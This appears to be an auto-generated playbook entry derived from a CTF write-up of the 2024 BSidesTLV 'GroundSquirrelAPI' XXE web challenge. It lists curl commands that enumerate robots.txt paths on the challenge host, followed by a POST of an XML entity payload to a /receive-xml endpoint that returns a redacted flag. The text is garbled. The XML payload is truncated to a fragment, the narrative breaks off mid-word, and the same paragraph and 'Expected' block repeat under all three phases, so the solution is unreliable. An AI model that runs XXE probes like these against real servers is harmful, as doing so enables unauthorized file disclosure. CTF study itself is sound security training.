# GroundSquirrelAPI

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6CE1A48F0C5D4BAD`
> Repository: Dvd848/CTFs
> Original path: 2024_BSidesTLV/GroundSquirrelAPI.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2024_BSidesTLV/GroundSquirrelAPI.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xxe`
**Platform:** 2024 BSidesTLV
**Difficulty:** 

## Description

Our team found a development website as part of the external attack surface engagement, but the website seems unavailable for us. Try to find a way in any way and manipulate the application logic to get the flag. No DDOS allowed

## Concept

Our team found a development website as part of the external attack surface engagement, but the website seems unavailable for us. Try to find a way in any way and manipulate the application logic to get the flag. No DDOS allowed

## Objective

Reproduce the documented solution for GroundSquirrelAPI and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl

## Phases

### exploitation: Solution

The website itself indicates that it's under maintenance: Let's check robots.txt: A quick test to see which URLs are worth following: So we should check flag.txt and /welcome-tst. Here's flag.txt: /welcome-tst looks like a landing page for an API service: Ground Squirrel API Use our API to get updates about any blog you'd like! (click on the button "Check Updates" for simulation) Inspecting the sources, we find the following: While ./uploadContent is broken, ./uploadContent-tst does seem to retu

```bash
┌──(user@kali)-[/media/sf_CTFs/bsides/GroundSquirrelAPI]
└─$ curl https://bstlv24-groundsquirrelapi.chals.io/
Under maintenance. Please try later.
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/bsides/GroundSquirrelAPI]
└─$ curl https://bstlv24-groundsquirrelapi.chals.io/flag.txt
Allowed only from localhost.
...
┌──(user@kali)-[/media/sf_CTFs/bsides/GroundSquirrelAPI]
└─$ curl -X POST -H "Content-Type: application/xml" --data ']>&test;' https://bstlv24-groundsquirrelapi.chals.io/receive-xml
{"status":"ok","payload":"<REDACTED_FLAG>"}

### exploitation: Solution (command 2)

The website itself indicates that it's under maintenance: Let's check robots.txt: A quick test to see which URLs are worth following: So we should check flag.txt and /welcome-tst. Here's flag.txt: /welcome-tst looks like a landing page for an API service: Ground Squirrel API Use our API to get updates about any blog you'd like! (click on the button "Check Updates" for simulation) Inspecting the sources, we find the following: While ./uploadContent is broken, ./uploadContent-tst does seem to retu

```bash
┌──(user@kali)-[/media/sf_CTFs/bsides/GroundSquirrelAPI]
└─$ curl https://bstlv24-groundsquirrelapi.chals.io/robots.txt
User-agent: Googlebot
Disallow: /flag.txt
Disallow: /nogooglebot/
Disallow: /testeing
Disallow: /flag
Disallow: /blog-tst
Disallow: /flag-tst
Disallow: /raltime-tst
Disallow: /images
Disallow: /uploads
Disallow: /welcome-tst
Disallow: /D0notCheck
Disallow: /backups
Disallow: /download
Disallow: /bak
Disallow: /xmlapi
User-agent: *
Sitemap: sitemap.xml
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/bsides/GroundSquirrelAPI]
└─$ curl https://bstlv24-groundsquirrelapi.chals.io/flag.txt
Allowed only from localhost.
...
┌──(user@kali)-[/media/sf_CTFs/bsides/GroundSquirrelAPI]
└─$ curl -X POST -H "Content-Type: application/xml" --data ']>&test;' https://bstlv24-groundsquirrelapi.chals.io/receive-xml
{"status":"ok","payload":"<REDACTED_FLAG>"}

### exploitation: Solution (command 3)

The website itself indicates that it's under maintenance: Let's check robots.txt: A quick test to see which URLs are worth following: So we should check flag.txt and /welcome-tst. Here's flag.txt: /welcome-tst looks like a landing page for an API service: Ground Squirrel API Use our API to get updates about any blog you'd like! (click on the button "Check Updates" for simulation) Inspecting the sources, we find the following: While ./uploadContent is broken, ./uploadContent-tst does seem to retu

```bash
┌──(user@kali)-[/media/sf_CTFs/bsides/GroundSquirrelAPI]
└─$ curl -s https://bstlv24-groundsquirrelapi.chals.io/robots.txt | grep Disallow | awk '{ print $2 }' | while read -r address; do status_code=$(curl -o /dev/null -s -w "%{http_co
de}" "https://bstlv24-groundsquirrelapi.chals.io$address"); echo "Path: $address, Status Code: $status_code"; done
Path: /flag.txt, Status Code: 200
Path: /nogooglebot/, Status Code: 404
Path: /testeing, Status Code: 404
Path: /flag, Status Code: 404
Path: /blog-tst, Status Code: 404
Path: /flag-tst, Status Code: 404
Path: /raltime-tst, Status Code: 404
Path: /images, Status Code: 404
Path: /uploads, Status Code: 404
Path: /welcome-tst, Status Code: 200
Path: /D0notCheck, Status Code: 404
Path: /backups, Status Code: 404
Path: /download, Status Code: 404
Path: /bak, Status Code: 404
Path: /xmlapi, Status Code: 404
```

**Expected:** ┌──(user@kali)-[/media/sf_CTFs/bsides/GroundSquirrelAPI]
└─$ curl https://bstlv24-groundsquirrelapi.chals.io/flag.txt
Allowed only from localhost.
...
┌──(user@kali)-[/media/sf_CTFs/bsides/GroundSquirrelAPI]
└─$ curl -X POST -H "Content-Type: application/xml" --data ']>&test;' https://bstlv24-groundsquirrelapi.chals.io/receive-xml
{"status":"ok","payload":"<REDACTED_FLAG>"}

## Source

- Repository: `Dvd848/CTFs`
- Path: `2024_BSidesTLV/GroundSquirrelAPI.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2024_BSidesTLV/GroundSquirrelAPI.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
